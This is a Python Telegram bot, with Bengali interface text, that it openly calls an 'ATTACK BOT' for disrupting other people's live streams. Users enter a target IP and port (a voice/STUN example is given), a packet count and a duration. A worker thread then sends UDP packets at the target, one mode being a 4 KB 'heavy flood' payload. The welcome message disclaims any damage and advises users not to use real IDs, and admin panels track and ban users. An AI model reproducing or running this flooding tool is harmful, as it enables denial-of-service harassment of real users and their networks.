import os
import json
import socket
import time
import threading
import telebot
from telebot import types

SUPER_ADMINS = {8839750607, 7871224176}
DATA_FILE = "bot_panel_data.json"

# র‍্যান্ডম নয়—নির্দিষ্ট প্যাটার্নের ৪০৯৬ বাইট (4 KB) শক্তিশালী ফ্লাড পেলোড
FIXED_FLOOD_PAYLOAD = (b"PACKET_FRAME_BLOCK_0123456789ABCDEF_PAYLOAD_CHECK_" * 85)[:4096]
PACKETS_PER_SECOND = 90


def load_data():
    default = {
        "users": {},         # {str(uid): {"name": ..., "username": ..., "banned": False}}
        "bot_users": {},     # {str(bot_id): [str(uid), ...]}
        "launched_bots": {}  # {str(bot_id): {"username": ..., "first_name": ..., "owner_admin_id": ..., "last_started": ...}}
    }
    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                for k, v in default.items():
                    if k not in data:
                        data[k] = v
                return data
        except Exception:
            pass
    return default


def save_data(data):
    try:
        with open(DATA_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
    except Exception:
        pass


panel_data = load_data()


def get_token():
    env_token = os.environ.get("BOT_TOKEN", "").strip()
    if env_token and ":" in env_token and len(env_token) > 20:
        return env_token

    while True:
        token = input("আপনার Telegram Bot Token দিন: ").strip()
        if ":" in token and len(token) > 20:
            return token
        print("❌ সঠিক টোকেন দিন (যেমন: 123456789:ABCdefGHIjklMNOpqrsTUVwxyz)।")


def get_bot_admin_id():
    env_admin = os.environ.get("BOT_ADMIN_ID", "").strip()
    if env_admin.isdigit():
        print(f"ℹ️ Environment থেকে Admin ID নেওয়া হয়েছে: {env_admin}")
        return int(env_admin)

    while True:
        admin_in = input("এই বট এর জন্য Admin ID দিন (শুধু নাম্বার): ").strip()
        if admin_in.isdigit():
            return int(admin_in)
        print("❌ সঠিক Admin ID দিন (শুধু নাম্বার)।")


TOKEN = get_token()
BOT_ADMIN_ID = get_bot_admin_id()
bot = telebot.TeleBot(TOKEN)

try:
    me = bot.get_me()
    BOT_ID = str(me.id)
    BOT_USERNAME = f"@{me.username}" if me.username else "Unknown"
    BOT_FIRST_NAME = me.first_name or "Bot"
except Exception:
    BOT_ID = TOKEN.split(":")[0]
    BOT_USERNAME = "Unknown"
    BOT_FIRST_NAME = "Bot"

panel_data["launched_bots"][BOT_ID] = {
    "username": BOT_USERNAME,
    "first_name": BOT_FIRST_NAME,
    "owner_admin_id": BOT_ADMIN_ID,
    "last_started": time.strftime("%Y-%m-%d %H:%M:%S")
}
panel_data["bot_users"].setdefault(BOT_ID, [])
save_data(panel_data)


def record_user(m):
    u = m.from_user
    if not u:
        return False
    uid_str = str(u.id)
    if uid_str not in panel_data["users"]:
        panel_data["users"][uid_str] = {
            "name": u.full_name or "Unknown",
            "username": f"@{u.username}" if u.username else "No Username",
            "banned": False
        }
    else:
        panel_data["users"][uid_str]["name"] = u.full_name or panel_data["users"][uid_str].get("name", "Unknown")
        panel_data["users"][uid_str]["username"] = f"@{u.username}" if u.username else panel_data["users"][uid_str].get("username", "No Username")

    b_users = panel_data["bot_users"].setdefault(BOT_ID, [])
    if uid_str not in b_users:
        b_users.append(uid_str)

    save_data(panel_data)
    return panel_data["users"][uid_str].get("banned", False)


def is_banned_check(user_id):
    if not user_id:
        return False
    if int(user_id) in SUPER_ADMINS:
        return False
    return panel_data.get("users", {}).get(str(user_id), {}).get("banned", False)


def build_menu(user_id):
    menu = types.ReplyKeyboardMarkup(resize_keyboard=True)
    menu.add(types.KeyboardButton("👾 LAUNCH ATTACK"))
    if int(user_id) in SUPER_ADMINS:
        menu.add(types.KeyboardButton("👑 অ্যাডমিন প্যানেল"))
    if int(user_id) == int(BOT_ADMIN_ID):
        menu.add(types.KeyboardButton("🛠️ বট অ্যাডমিন প্যানেল"))
    return menu


user_data = {}
active_runs = {}
active_runs_lock = threading.Lock()


def send_super_admin_panel(chat_id):
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("📊 ইউজার রিপোর্ট", callback_data="sa_user_report"))
    markup.add(types.InlineKeyboardButton("🤖 চালু হওয়া বট লিস্ট", callback_data="sa_bot_list"))
    bot.send_message(chat_id, "👑 সুপার অ্যাডমিন প্যানেল", reply_markup=markup)


def send_bot_admin_panel(chat_id):
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("📊 ইউজার রিপোর্ট", callback_data="ba_user_report"))
    bot.send_message(chat_id, "🛠️ বট অ্যাডমিন প্যানেল", reply_markup=markup)


@bot.message_handler(commands=['admin'])
def admin_cmd(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    record_user(m)

    if int(uid) in SUPER_ADMINS:
        send_super_admin_panel(m.chat.id)
    if int(uid) == int(BOT_ADMIN_ID):
        send_bot_admin_panel(m.chat.id)
    if int(uid) not in SUPER_ADMINS and int(uid) != int(BOT_ADMIN_ID):
        bot.send_message(
            m.chat.id,
            f"❌ আপনি অ্যাডমিন নন।\nআপনার ID: `{uid}`\nBot Admin ID: `{BOT_ADMIN_ID}`",
            parse_mode="Markdown"
        )


@bot.message_handler(func=lambda m: m.text == "👑 অ্যাডমিন প্যানেল")
def super_admin_btn(m):
    if int(m.from_user.id) in SUPER_ADMINS:
        send_super_admin_panel(m.chat.id)
    else:
        bot.send_message(m.chat.id, "❌ শুধুমাত্র সুপার অ্যাডমিন এই প্যানেল ব্যবহার করতে পারবেন।")


@bot.message_handler(func=lambda m: m.text == "🛠️ বট অ্যাডমিন প্যানেল")
def bot_admin_btn(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    if int(uid) == int(BOT_ADMIN_ID) or int(uid) in SUPER_ADMINS:
        send_bot_admin_panel(m.chat.id)
    else:
        bot.send_message(m.chat.id, "❌ আপনার এই প্যানেলের অনুমতি নেই।")


@bot.callback_query_handler(func=lambda c: c.data == "sa_user_report")
def sa_user_report_cb(c):
    if int(c.from_user.id) not in SUPER_ADMINS:
        bot.answer_callback_query(c.id, "❌ অনুমতি নেই।", show_alert=True)
        return

    users = panel_data.get("users", {})
    if not users:
        bot.send_message(c.message.chat.id, "📊 ইউজার রিপোর্ট\n\nকোনো ইউজার পাওয়া যায়নি।")
        bot.answer_callback_query(c.id)
        return

    bot.send_message(c.message.chat.id, f"📊 ইউজার রিপোর্ট (মোট: {len(users)} জন)")
    for uid_str, info in users.items():
        status_txt = "🚫 ব্যান" if info.get("banned") else "✅ সক্রিয়"
        btn_txt = "✅ আনব্যান" if info.get("banned") else "🚫 ব্যান"
        text = (
            f"👤 নাম: {info.get('name', 'Unknown')}\n"
            f"🆔 আইডি: {uid_str}\n"
            f"🔗 ইউজারনেম: {info.get('username', 'No Username')}\n"
            f"📌 অবস্থা: {status_txt}"
        )
        mk = types.InlineKeyboardMarkup()
        mk.add(types.InlineKeyboardButton(btn_txt, callback_data=f"toggle_ban_{uid_str}"))
        bot.send_message(c.message.chat.id, text, reply_markup=mk)
    bot.answer_callback_query(c.id)


@bot.callback_query_handler(func=lambda c: c.data.startswith("toggle_ban_"))
def toggle_ban_cb(c):
    if int(c.from_user.id) not in SUPER_ADMINS:
        bot.answer_callback_query(c.id, "❌ অনুমতি নেই।", show_alert=True)
        return

    target_uid = c.data.replace("toggle_ban_", "", 1)
    if target_uid not in panel_data.get("users", {}):
        bot.answer_callback_query(c.id, "ইউজার পাওয়া যায়নি।", show_alert=True)
        return

    if int(target_uid) in SUPER_ADMINS:
        bot.answer_callback_query(c.id, "সুপার অ্যাডমিনকে ব্যান করা যাবে না।", show_alert=True)
        return

    current_banned = panel_data["users"][target_uid].get("banned", False)
    new_banned = not current_banned
    panel_data["users"][target_uid]["banned"] = new_banned
    save_data(panel_data)

    info = panel_data["users"][target_uid]
    status_txt = "🚫 ব্যান" if new_banned else "✅ সক্রিয়"
    btn_txt = "✅ আনব্যান" if new_banned else "🚫 ব্যান"
    text = (
        f"👤 নাম: {info.get('name', 'Unknown')}\n"
        f"🆔 আইডি: {target_uid}\n"
        f"🔗 ইউজারনেম: {info.get('username', 'No Username')}\n"
        f"📌 অবস্থা: {status_txt}"
    )
    mk = types.InlineKeyboardMarkup()
    mk.add(types.InlineKeyboardButton(btn_txt, callback_data=f"toggle_ban_{target_uid}"))
    try:
        bot.edit_message_text(text, c.message.chat.id, c.message.message_id, reply_markup=mk)
    except Exception:
        pass
    bot.answer_callback_query(c.id, "আপডেট হয়েছে।")


@bot.callback_query_handler(func=lambda c: c.data == "sa_bot_list")
def sa_bot_list_cb(c):
    if int(c.from_user.id) not in SUPER_ADMINS:
        bot.answer_callback_query(c.id, "❌ অনুমতি নেই।", show_alert=True)
        return

    bots_map = panel_data.get("launched_bots", {})
    if not bots_map:
        bot.send_message(c.message.chat.id, "🤖 চালু হওয়া বট লিস্ট\n\nকোনো বট লিস্টে নেই।")
        bot.answer_callback_query(c.id)
        return

    lines = ["🤖 চালু হওয়া বট লিস্ট:\n"]
    for idx, (b_id, b_info) in enumerate(bots_map.items(), start=1):
        owner_id = b_info.get("owner_admin_id", "Unknown")
        owner_info = panel_data.get("users", {}).get(str(owner_id), {})
        owner_display = f"{owner_info.get('name', 'Admin')} ({owner_id})" if owner_info else str(owner_id)
        lines.append(
            f"{idx}. {b_info.get('first_name', 'Bot')} ({b_info.get('username', 'Unknown')})\n"
            f"   Bot ID: {b_id}\n"
            f"   চালু করেছে / অ্যাডমিন: {owner_display}\n"
            f"   শেষ চালু: {b_info.get('last_started', '-')}"
        )
    bot.send_message(c.message.chat.id, "\n\n".join(lines))
    bot.answer_callback_query(c.id)


@bot.callback_query_handler(func=lambda c: c.data == "ba_user_report")
def ba_user_report_cb(c):
    uid = int(c.from_user.id)
    if uid != int(BOT_ADMIN_ID) and uid not in SUPER_ADMINS:
        bot.answer_callback_query(c.id, "❌ অনুমতি নেই।", show_alert=True)
        return

    uid_list = panel_data.get("bot_users", {}).get(BOT_ID, [])
    users_map = panel_data.get("users", {})

    if not uid_list:
        bot.send_message(c.message.chat.id, "📊 ইউজার রিপোর্ট\n\nএই বট এখনো কেউ ইউজ করেনি।")
        bot.answer_callback_query(c.id)
        return

    lines = [f"📊 ইউজার রিপোর্ট (মোট: {len(uid_list)} জন):\n"]
    for idx, uid_str in enumerate(uid_list, start=1):
        u_info = users_map.get(uid_str, {})
        lines.append(
            f"{idx}. {u_info.get('name', 'Unknown')} | ID: {uid_str} | {u_info.get('username', 'No Username')}"
        )
    bot.send_message(c.message.chat.id, "\n".join(lines))
    bot.answer_callback_query(c.id)


@bot.message_handler(commands=['start'])
def start(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    record_user(m)
    bot.send_message(
        m.chat.id,
        "ATTACK BOT\n\nতুমারে আমাদের এই attack বট এ স্বাগতম 💯❤️।\n"
        "তুমি যার লাইভ স্ট্রিম এ অ্যাটাক দিবা , তাকে একদম ভরে দিবে😄😂💯।\n"
        "সিলেক্ট করা নির্দিষ্ট প্যাকেট পাঠিয়ে টেস্ট করা যাবে 💯👾 \n"
        "আর যদি কারো আইডি বা অন্য কোন ক্ষতি হয় তাহলে এটার দায়ি আমরা না 🙂।\n"
        "নিয়ম মেনে চলুন 👇👇\n\n"
        "১.রিয়েল আইডি ইউজ করবেন না 💯\n"
        "২.প্যাকেট অনেক বেশি দিলে নেটওয়ার্ক শ্লো হতে পারে। অ্যাটাক শেষ হলে ঠিক হয়ে যাবে💯\n"
        "৩.কেও অযথা কারো লাইভে অ্যাটাক দিবেন না💯\n"
        "৪.কেও বট টা আনলিমিটেড ভেবে ইউজ করবেন না , এতে আপনার ক্ষতি হতে পারে💯\n\n"
        "যদি কোন প্রশ্ন বা কিছু জানার থাকলে আমাকে মেসেজ করুন 👇👇\n\n@admin",
        reply_markup=build_menu(uid)
    )


@bot.message_handler(func=lambda m: m.text == "👾 LAUNCH ATTACK")
def ask_ip(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    record_user(m)
    bot.send_message(m.chat.id, "👾 LAUNCH ATTACK\n\nলাইভ স্ট্রিম এর IP দাও।\nযেমন: 149.154.167.51")
    bot.register_next_step_handler(m, ask_port)


def ask_port(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    ip = (m.text or "").strip()
    parts = ip.split(".")
    if len(parts) != 4:
        bot.send_message(m.chat.id, "❌ IP ঠিক নাই। আবার দাও।\nযেমন: 149.154.167.51", reply_markup=build_menu(uid))
        return
    user_data[uid] = {"ip": ip}
    bot.send_message(m.chat.id, f"✅ IP: {ip}\n\nএখন Port দাও।\nযেমন: 3478")
    bot.register_next_step_handler(m, ask_packet_count)


def ask_packet_count(m):
    uid = m.from_user.id
    if is_banned_check(uid):
        bot.send_message(m.chat.id, "❌ আপনি ব্যান আছেন।")
        return
    try:
        port = int((m.text or "").strip())
    except ValueError:
        bot.send_message(m.chat.id, "❌ Port ঠিক নাই। শুধু নাম্বার দাও। যেমন: 3478", reply_markup=build_menu(uid))
        return
    if port < 1 or port > 65535:
        bot.send_message(m.chat.id, "❌ Port 1 থেকে 65535 এর মধ্যে হতে হবে।", reply_markup=build_menu(uid))
        return
    user_data[uid]["port"] = port

    markup = types.InlineKeyboardMarkup()
    markup.add(
        types.InlineKeyboardButton("📦 50 টা প্যাকেট", callback_data="pkt_50"),
        types.InlineKeyboardButton("📦 100 টা প্যাকেট", callback_data="pkt_100")
    )
    markup.add(
        types.InlineKeyboardButton("📦 200 টা প্যাকেট", callback_data="pkt_200"),
        types.InlineKeyboardButton("📦 500 টা প্যাকেট", callback_data="pkt_500")
    )
    markup.add(
        types.InlineKeyboardButton("📦 1000 টা প্যাকেট", callback_data="pkt_1000"),
        types.InlineKeyboardButton("📦 2000 টা প্যাকেট", callback_data="pkt_2000")
    )
    markup.add(
        types.InlineKeyboardButton("📦 5000 টা প্যাকেট", callback_data="pkt_5000")
    )
    bot.send_message(
        m.chat.id,
        f"✅ IP: {user_data[uid]['ip']}\n✅ Port: {port}\n\nঠিক কয়টা প্যাকেট পাঠাবো?",
        reply_markup=markup
    )


@bot.callback_query_handler(func=lambda c: c.data.startswith("pkt_"))
def ask_duration(c):
    uid = c.from_user.id
    if is_banned_check(uid):
        bot.answer_callback_query(c.id, "❌ আপনি ব্যান আছেন।", show_alert=True)
        return
    if uid not in user_data or "port" not in user_data[uid]:
        bot.send_message(c.message.chat.id, "আগে IP আর Port দাও।", reply_markup=build_menu(uid))
        bot.answer_callback_query(c.id)
        return

    pkt_total = int(c.data.split("_")[1])
    user_data[uid]["pkt_total"] = pkt_total

    markup = types.InlineKeyboardMarkup()
    markup.add(
        types.InlineKeyboardButton("⏱️ 10 সেকেন্ড", callback_data="dur_10"),
        types.InlineKeyboardButton("⏱️ 20 সেকেন্ড", callback_data="dur_20")
    )
    markup.add(
        types.InlineKeyboardButton("⏱️ 30 সেকেন্ড", callback_data="dur_30"),
        types.InlineKeyboardButton("⏱️ 40 সেকেন্ড", callback_data="dur_40")
    )
    markup.add(
        types.InlineKeyboardButton("⏱️ 50 সেকেন্ড", callback_data="dur_50"),
        types.InlineKeyboardButton("⏱️ 60 সেকেন্ড", callback_data="dur_60")
    )
    bot.send_message(
        c.message.chat.id,
        f"✅ IP: {user_data[uid]['ip']}\n✅ Port: {user_data[uid]['port']}\n"
        f"✅ পরিমাণ: ঠিক {pkt_total} টা প্যাকেট\n\nকতক্ষণ ধরে পাঠাবো?",
        reply_markup=markup
    )
    bot.answer_callback_query(c.id)


@bot.callback_query_handler(func=lambda c: c.data.startswith("dur_"))
def ask_packet_type(c):
    uid = c.from_user.id
    if is_banned_check(uid):
        bot.answer_callback_query(c.id, "❌ আপনি ব্যান আছেন।", show_alert=True)
        return
    if uid not in user_data or "pkt_total" not in user_data[uid]:
        bot.send_message(c.message.chat.id, "আগে IP, Port আর প্যাকেট সিলেক্ট করো।", reply_markup=build_menu(uid))
        bot.answer_callback_query(c.id)
        return

    duration = int(c.data.split("_")[1])
    user_data[uid]["duration"] = duration

    markup = types.InlineKeyboardMarkup()
    markup.add(
        types.InlineKeyboardButton("📡 Ping Packet", callback_data="mode_ping"),
        types.InlineKeyboardButton("🌊 Heavy Fixed Flood (4KB)", callback_data="mode_flood")
    )
    bot.send_message(
        c.message.chat.id,
        f"✅ IP: {user_data[uid]['ip']}\n✅ Port: {user_data[uid]['port']}\n"
        f"✅ পরিমাণ: ঠিক {user_data[uid]['pkt_total']} টা প্যাকেট\n✅ সময়: {duration} সেকেন্ড\n\nকোন ধরনের প্যাকেট পাঠাবো?",
        reply_markup=markup
    )
    bot.answer_callback_query(c.id)


@bot.callback_query_handler(func=lambda c: c.data.startswith("stop_run_"))
def stop_packet_run(c):
    run_id = c.data.replace("stop_run_", "", 1)
    with active_runs_lock:
        run_info = active_runs.get(run_id)
        if not run_info:
            bot.answer_callback_query(c.id, "এই প্রসেসটি ইতিমধ্যে শেষ হয়ে গেছে।", show_alert=False)
            return
        if int(c.from_user.id) != int(run_info["uid"]) and int(c.from_user.id) not in SUPER_ADMINS and int(c.from_user.id) != int(BOT_ADMIN_ID):
            bot.answer_callback_query(c.id, "❌ আপনি এটি বন্ধ করতে পারবেন না।", show_alert=True)
            return
        run_info["stop_event"].set()

    bot.answer_callback_query(c.id, "🛑 অফ করা হচ্ছে...")
    try:
        bot.edit_message_reply_markup(c.message.chat.id, c.message.message_id, reply_markup=None)
    except Exception:
        pass


def run_exact_packet_worker(chat_id, uid, ip, port, pkt_total, duration, pkt_mode="flood", run_id="", stop_event=None):
    if stop_event is None:
        stop_event = threading.Event()

    is_flood = (pkt_mode == "flood")
    payload = FIXED_FLOOD_PAYLOAD if is_flood else b"vc-ping"
    payload_size = len(payload)
    gap = 1.0 / PACKETS_PER_SECOND

    mode_label = f"🌊 Heavy Fixed Flood ({payload_size}B)" if is_flood else f"📡 Ping Packet ({payload_size}B)"

    stop_markup = types.InlineKeyboardMarkup()
    stop_markup.add(types.InlineKeyboardButton("🛑 অফ করো", callback_data=f"stop_run_{run_id}"))

    status_msg = bot.send_message(
        chat_id,
        f"শুরু হচ্ছে 😄...\n\nIP: {ip}\nPort: {port}\nMode: {mode_label}\n"
        f"স্পিড: প্রতি সেকেন্ডে {PACKETS_PER_SECOND} টা প্যাকেট\n"
        f"নির্ধারিত সময়: {duration} সেকেন্ড (অফ না করা পর্যন্ত চলবে)...",
        reply_markup=stop_markup
    )

    sent = 0
    success = 0
    stopped_early = False
    start_time = time.time()

    udp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp_sock.settimeout(0.05)

    try:
        while time.time() - start_time < duration:
            if stop_event.is_set():
                stopped_early = True
                break
            try:
                udp_sock.sendto(payload, (ip, port))
                sent += 1
                success += 1
            except Exception:
                pass
            time.sleep(gap)
    finally:
        udp_sock.close()
        with active_runs_lock:
            active_runs.pop(run_id, None)
        try:
            bot.edit_message_reply_markup(chat_id, status_msg.message_id, reply_markup=None)
        except Exception:
            pass

    actual_time = round(time.time() - start_time, 2)
    total_bytes = sent * payload_size
    total_kb = round(total_bytes / 1024, 2)
    status_note = "🛑 অফ বাটনে ক্লিক করে মাঝপথে বন্ধ করা হয়েছে!" if stopped_early else "✅ নির্ধারিত সময় শেষ হওয়ায় সম্পন্ন হয়েছে!"

    result = (
        f"PACKET REPORT\n\n"
        f"IP: {ip}\n"
        f"Port: {port}\n"
        f"Mode: {mode_label}\n"
        f"স্পিড: {PACKETS_PER_SECOND} pkt/sec\n"
        f"নির্ধারিত সময়: {duration} সেকেন্ড\n"
        f"মোট পাঠানো হয়েছে: {sent} টা\n"
        f"সফল: {success} টা\n"
        f"মোট ডেটা: {total_bytes} bytes ({total_kb} KB)\n"
        f"আসল সময়: {actual_time} সেকেন্ড\n\n"
        f"{status_note}"
    )

    bot.send_message(chat_id, result, reply_markup=build_menu(uid))


@bot.callback_query_handler(func=lambda c: c.data.startswith("mode_"))
def do_send_packets(c):
    uid = c.from_user.id
    if is_banned_check(uid):
        bot.answer_callback_query(c.id, "❌ আপনি ব্যান আছেন।", show_alert=True)
        return
    if uid not in user_data or "duration" not in user_data[uid]:
        bot.send_message(c.message.chat.id, "আগে IP, Port, প্যাকেট আর সময় সিলেক্ট করো।", reply_markup=build_menu(uid))
        bot.answer_callback_query(c.id)
        return

    ip = user_data[uid]["ip"]
    port = user_data[uid]["port"]
    pkt_total = user_data[uid]["pkt_total"]
    duration = user_data[uid]["duration"]
    pkt_mode = c.data.split("_", 1)[1]

    run_id = f"{uid}_{int(time.time() * 1000)}"
    stop_event = threading.Event()
    with active_runs_lock:
        active_runs[run_id] = {"uid": uid, "stop_event": stop_event}

    bot.answer_callback_query(c.id, f"প্রতি সেকেন্ডে {PACKETS_PER_SECOND} টা প্যাকেট পাঠানো হচ্ছে...")
    threading.Thread(
        target=run_exact_packet_worker,
        args=(c.message.chat.id, uid, ip, port, pkt_total, duration, pkt_mode, run_id, stop_event),
        daemon=True
    ).start()


if __name__ == "__main__":
    print("Bot cholche...")
    bot.infinity_polling(none_stop=True)
